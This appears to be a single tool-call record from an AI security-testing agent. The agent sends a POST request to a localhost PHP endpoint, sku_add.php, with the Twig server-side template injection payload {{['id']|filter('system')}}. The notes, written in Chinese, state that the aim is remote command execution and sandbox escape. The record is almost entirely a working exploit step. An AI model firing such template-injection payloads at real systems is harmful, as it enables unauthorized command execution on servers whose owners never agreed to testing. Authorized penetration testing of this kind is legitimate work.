# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 写入Twig 3.x filter RCE payload验证沙箱逃逸

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 观察/sku_system.php是否回显命令执行结果或报错差异","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"sku={{['id']|filter('system')}}\u0026name=ssti_filter_test\u0026description=test","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_add.php"},"human_readable_thought":"写入Twig 3.x filter RCE payload验证沙箱逃逸","identifier":"twig_ssti_filter_rce_test","next_movements":[{"id":"vuln_exploit","op":"doing"}]}
```

